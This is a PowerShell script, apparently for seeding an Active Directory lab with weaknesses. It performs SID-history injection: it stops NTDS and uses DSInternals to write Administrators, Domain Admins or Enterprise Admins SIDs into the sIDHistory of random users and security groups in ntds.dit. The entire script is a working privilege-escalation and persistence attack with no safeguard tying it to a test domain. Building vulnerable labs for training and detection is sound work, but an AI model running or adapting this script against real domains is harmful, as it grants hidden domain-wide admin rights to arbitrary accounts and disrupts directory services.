#if the dsinternals module exists perform some sidhistory attacks
#Install-Module DSInternals -RequiredVersion 4.14 -Force
# DSInternals 4.15 and later no longer export Add-ADDBSidHistory, and autoload would pick the
# newest installed version, so import the newest one up to 4.14 explicitly.
$dsi = Get-Module -ListAvailable -Name dsinternals | Where-Object { $_.Version -le [version]'4.14' } | Sort-Object Version -Descending | Select-Object -First 1
if ($dsi) {
    Import-Module -Name dsinternals -RequiredVersion $dsi.Version -Force

    $users=(get-aduser -filter *)| get-random -count 10
    # Security groups only (groupType bit 0x80000000): sIDHistory needs a security principal and
    # Add-ADDBSidHistory throws on a distribution group. Built-in critical groups are left alone.
    $groups=(get-adgroup -LDAPFilter '(&(groupType:1.2.840.113556.1.4.803:=2147483648)(!(isCriticalSystemObject=TRUE)))')| get-random -count 10
    $administrators = get-adgroup administrators
    $domadmins = get-adgroup 'domain admins'
    $entadmins = get-adgroup 'enterprise admins'
    # stop-service -force also stops every service that depends on ntds (direct or indirect, listed
    # in stop order), and start-service ntds brings back only ntds, so restart those in the finally.
    $ntdsDependents = @(get-service ntds -DependentServices | ? { $_.Status -eq 'Running' })
    [array]::Reverse($ntdsDependents)
    stop-service ntds -force
    try {
    $users|%{
        $rando = 1..3|get-random
        if ($rando -eq 1){
            Add-ADDBSidHistory -samaccountname $_.samaccountname -sidhistory $administrators.sid -DBPath c:\windows\ntds\ntds.dit -Force
        }elseif($rando -eq 2){
                Add-ADDBSidHistory -samaccountname $_.samaccountname -sidhistory $domadmins.sid -DBPath c:\windows\ntds\ntds.dit -Force
            
        }else{
            Add-ADDBSidHistory -samaccountname $_.samaccountname -sidhistory $entadmins.sid -DBPath c:\windows\ntds\ntds.dit -Force
        }
         
    }
    $groups|%{
        $rando = 1..3|get-random
        if ($rando -eq 1){
            Add-ADDBSidHistory -samaccountname $_.samaccountname -sidhistory $administrators.sid -DBPath c:\windows\ntds\ntds.dit -Force
        }elseif($rando -eq 2){
                Add-ADDBSidHistory -samaccountname $_.samaccountname -sidhistory $domadmins.sid -DBPath c:\windows\ntds\ntds.dit -Force
            
        }else{
            Add-ADDBSidHistory -samaccountname $_.samaccountname -sidhistory $entadmins.sid -DBPath c:\windows\ntds\ntds.dit -Force
        }

    }
    } finally {
        start-service ntds
        $ntdsDependents | % { start-service -Name $_.Name }
        # ADWS (what every *-AD* cmdlet talks to) does not depend on ntds, so it keeps running, drops
        # the directory instance while ntds is down (event 1201) and keeps failing with "The operation
        # failed because of a bad parameter" after ntds is back. Restart it and wait until AD answers.
        restart-service adws -force
        $deadline = (get-date).AddMinutes(5)
        while ($true) {
            try { [void](get-addomain -ErrorAction Stop); break }
            catch {
                if ((get-date) -gt $deadline) { throw "Get-ADDomain still fails 5 minutes after restarting ntds and adws: $($_.Exception.Message)" }
                start-sleep -seconds 5
            }
        }
    }
}
else {
    throw "SIDHistory attack requires DSInternals 4.14 or older (4.15 and later no longer export Add-ADDBSidHistory), which is not installed. Install it with: Install-Module DSInternals -RequiredVersion 4.14 -Force"
}